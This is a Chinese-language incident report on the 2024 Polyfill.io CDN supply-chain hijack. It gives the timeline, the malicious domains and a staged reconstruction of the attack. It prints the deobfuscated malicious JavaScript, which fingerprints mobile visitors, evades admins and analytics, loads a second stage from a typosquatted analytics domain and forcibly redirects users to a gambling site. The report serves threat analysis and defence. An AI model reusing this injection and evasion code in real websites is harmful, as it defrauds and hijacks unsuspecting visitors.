# [事件] Polyfill.io域名收购供应链劫持向超十万网站注入恶意重定向脚本

* **攻击类型**：金融欺诈 / Web 供应链投毒与第三方 CDN 恶意脚本注入（移动端定向无感重定向至博彩与欺诈落地页）
* **活跃时间与地区**：关联域名投毒活动至少自 **2023 年 6 月** 起持续；`cdn.polyfill.io` 域名与 GitHub 账号于 **2024 年 2 月** 被收购，Sansec 于 **2024 年 6 月 25 日** 公开披露（6 月 25–28 日持续更新） · 全球范围 · 波及 **超 10 万个（100K+）** 引用 `cdn.polyfill.io` 的下游网站（包括 JSTOR、Intuit、World Economic Forum 等知名站点以及大量电商站点）；事件披露后 Google 于 6 月 25 日开始拦截引用 `polyfill.io` 的电商站点 Google Ads，6 月 26 日披露方 Sansec 与率先报道的 BleepingComputer 遭遇 DDoS 攻击，6 月 27 日 Cloudflare 实施实时重写拦截且域名注册商 Namecheap 将 `polyfill.io` 置为 Hold 暂停解析
* **涉事软件与样本**：
  * **被劫持供应链入口**：`cdn.polyfill.io`（`polyfill.js` 开源库及关联 GitHub 账号）
  * **同源关联恶意 CDN / 脚本域名（2023 年 6 月起关联使用）**：`bootcdn.net`、`bootcss.com`（`https://cdn.bootcss.com/highlight.js/9.7.0/highlight.min.js`）、`staticfile.net`、`staticfile.org`、`unionadjs.com`、`xhsbpza.com`、`union.macoms.la`（`https://union.macoms.la/jquery.min-4.0.2.js`）、`newcrbpc.com`（`https://newcrbpc.com/redirect?from=bscbc`）
  * **仿冒分析域名与重定向落地 URL**：`www.googie-anaiytics.com`（仿冒 `google-analytics.com`，载荷路径 `https://www.googie-anaiytics.com/html/checkcachehw.js`、`https://www.googie-anaiytics.com/ga.js`）、`https://kuurza.com/redirect?from=bitget`（指向体育博彩站点）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：供应链入口收购与舆情压制

* **行为序列与强迫交互**：
  1. **商业收购高信任依赖节点**：2024 年 2 月，一家中国公司收购了广受全球 10 万余家网站前端直接引用的 `polyfill.io` 域名及配套 GitHub 账号控制权。
  2. **清理仓库异议反馈**：自收购完成并开始借 `cdn.polyfill.io` 下发恶意脚本后，攻击运营方在 GitHub 仓库中迅速删除了开发者提交的相关投诉与告警 Issue，以延长隐蔽周期。
  3. **关联公共前端库同步投毒**：Sansec 后续溯源确认，同一行为体至少自 2023 年 6 月起即利用 `bootcdn.net`、`bootcss.com`、`staticfile.net`、`staticfile.org`、`unionadjs.com`、`xhsbpza.com`、`union.macoms.la`、`newcrbpc.com` 等多个域名分发类似恶意脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱骗话术。

#### 阶段 2：基于 HTTP 请求头与环境指纹的条件投毒

* **行为序列与强迫交互**：
  1. **服务端动态生成载荷**：当下游网站访客的浏览器请求 `cdn.polyfill.io` 时，恶意服务端依据请求的 HTTP 头部信息动态生成响应代码，针对不同访问来源下发差异化攻击载荷，从而规避常规安全扫描器抓取。
  2. **终端设备与时段双重筛选**：下发至前端的恶意 JavaScript 先通过 `navigator.userAgent` 匹配移动端设备，并利用 `isPc()` 检测 `navigator.platform`（排除 Windows 与 Mac 桌面平台），仅在移动端生效。
  3. **管理员身份避让与时段概率控制**：脚本检查 `document.cookie` 中是否包含 `admin_id` 或 `adminlevels`，若检测到站点管理员登录状态则放弃执行；对非管理员移动端访客，按本地小时数（0–2 点 10%、2–4 点 15%、4–7 点 20%、其余时段 10% 概率）触发跳转逻辑，同时针对特定域名（`www.dxtv1.com`、`www.ys752.com`、`shuanshu.com.com`）或特定 `document.referrer` 来源直接置位跳转。
  4. **统计平台避检延迟**：脚本扫描页面源码（`document.documentElement.outerHTML`），一旦发现百度统计（`hm.baidu.com`）、CNZZ（`.cnzz.com`）、51.la（`.51.la`）、Matomo（`.matomo.org`）、Google Analytics（`.google-analytics.com`）、Google Tag Manager（`.googletagmanager.com`）、Plausible（`.plausible.io`）或 StatCounter（`.statcounter.com`）等流量统计脚本，即使用 `setTimeout(..., 2000)` 延迟 2 秒执行，以规避异常跳出进入统计报表。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段诱骗话术（脚本全程在前端静默执行环境探测，不向访客展示任何提示框）。

#### 阶段 3：伪装分析域拉取二阶段跳转指令

* **行为序列与强迫交互**：
  1. **加载伪装 Google Analytics 的远端脚本**：当所有设备、Cookie 与概率条件均满足时，主载荷调用 `vfed_update(_redirectURL)`，向高度仿冒谷歌统计的 typo-squatting 域名请求二阶段脚本 `https://www.googie-anaiytics.com/html/checkcachehw.js`。
  2. **远端开关校验**：等待远端脚本加载完成后，校验全局变量 `usercache == true` 作为最终触发开关。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（通过仿冒域名 `www.googie-anaiytics.com` 伪装正常第三方统计请求）。

#### 阶段 4：移动端无感强制重定向至博彩/诈骗落地页

* **行为序列与强迫交互**：
  1. **劫持页面跳转**：在确认 `usercache == true` 后，脚本直接篡改 `window.location.href = _0x5ae1f8`（即 `https://kuurza.com/redirect?from=bitget` 等预设目标），在未经用户任何点击确认的情况下将正在浏览合法网站（含电商、媒体与大型机构门户）的移动端访客强行带离原站。
  2. **流量变现与下游处置**：访客最终被引导至体育博彩等涉诈落地页；事件曝光后，Google 广告风控开始封禁仍引用 `polyfill.io` 的电商站点广告投放，随后 Cloudflare 接管重写且 Namecheap 冻结了主域名解析。
* **真实诱骗原话 / 界面文案**：原文未披露重定向落地体育博彩站点的具体页面文案（跳转过程为脚本无感强跳）。

---

### 真实样本静态逆向与代码对抗特征

* **关键解码样本逻辑（源自 Sansec 取证还原，`tiaozhuan` 为原样本自带命名）**：
  * **桌面平台排斥检测（`isPc`）**：检查 `navigator.platform` 是否为 `Win32`、`Windows`、`Mac68K`、`MacPPC`、`Macintosh` 或 `MacIntel`，桌面端返回 `true` 并在外层条件 `!isPc()` 中阻断恶意跳转，同时包含反逆向保护机制。
  * **核心条件判定与延迟调度（`check_tiaozhuan`）**：

```javascript
function isPc() {
  try {
    var _isWin = navigator.platform == "Win32" || navigator.platform == "Windows",
        _isMac = navigator.platform == "Mac68K" || navigator.platform == "MacPPC" || navigator.platform == "Macintosh" || navigator.platform == "MacIntel";
    if (_isMac || _isWin) {
      return true;
    } else {
      return false;
    }
  } catch (_0x44e1f6) {
    return false;
  }
}

function vfed_update(_0x5ae1f8) {
  _0x5ae1f8 !== "" && loadJS("https://www.googie-anaiytics.com/html/checkcachehw.js", function() {
    if (usercache == true) {
      window.location.href = _0x5ae1f8;
    }
  });
}

function check_tiaozhuan() {
  var _isMobile = navigator.userAgent.match(/(phone|pad|pod|iPhone|iPod|ios|iPad|Android|Mobile|BlackBerry|IEMobile|MQQBrowser|JUC|Fennec|wOSBrowser|BrowserNG|WebOS|Symbian|Windows Phone)/i);
  if (_isMobile) {
    var _curHost = window.location.host,
        _ref = document.referrer,
        _redirectURL = "",
        _kuurzaBitGet = "https://kuurza.com/redirect?from=bitget",
        _rnd = Math.floor(Math.random() * 100 + 1),
        _date = new Date(),
        _hours = _date.getHours();
    if (_curHost.indexOf("www.dxtv1.com") !== -1 || _curHost.indexOf("www.ys752.com") !== -1) {
      _redirectURL = "https://kuurza.com/redirect?from=bitget";
    } else if (_curHost.indexOf("shuanshu.com.com") !== -1) {
      _redirectURL = "https://kuurza.com/redirect?from=bitget";
    } else if (_ref.indexOf(".") !== -1 && _ref.indexOf(_curHost) == -1) {
      _redirectURL = "https://kuurza.com/redirect?from=bitget";
    } else {
      if (_hours >= 0 && _hours < 2) {
        if (_rnd <= 10) { _redirectURL = _kuurzaBitGet; }
      } else if (_hours >= 2 && _hours < 4) {
        _rnd <= 15 && (_redirectURL = _kuurzaBitGet);
      } else if (_hours >= 4 && _hours < 7) {
        _rnd <= 20 && (_redirectURL = _kuurzaBitGet);
      } else {
        _hours >= 7 && _hours < 8
          ? _rnd <= 10 && (_redirectURL = _kuurzaBitGet)
          : _rnd <= 10 && (_redirectURL = _kuurzaBitGet);
      }
    }
    _redirectURL != "" && !isPc() &&
      document.cookie.indexOf("admin_id") == -1 &&
      document.cookie.indexOf("adminlevels") == -1 &&
      vfed_update(_redirectURL);
  }
}

let _outerPage = document.documentElement.outerHTML,
    bdtjfg = _outerPage.indexOf("hm.baidu.com") != -1;
let cnzfg = _outerPage.indexOf(".cnzz.com") != -1,
    wolafg = _outerPage.indexOf(".51.la") != -1;
let mattoo = _outerPage.indexOf(".matomo.org") != -1,
    aanaly = _outerPage.indexOf(".google-analytics.com") != -1;
let ggmana = _outerPage.indexOf(".googletagmanager.com") != -1,
    aplausix = _outerPage.indexOf(".plausible.io") != -1,
    statcct = _outerPage.indexOf(".statcounter.com") != -1;

bdtjfg || cnzfg || wolafg || mattoo || aanaly || ggmana || aplausix || statcct
  ? setTimeout(check_tiaozhuan, 2000)
  : check_tiaozhuan();
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Sansec: Polyfill Supply Chain Attack Hits 100K+ Sites](https://sansec.io/research/polyfill-supply-chain-attack)
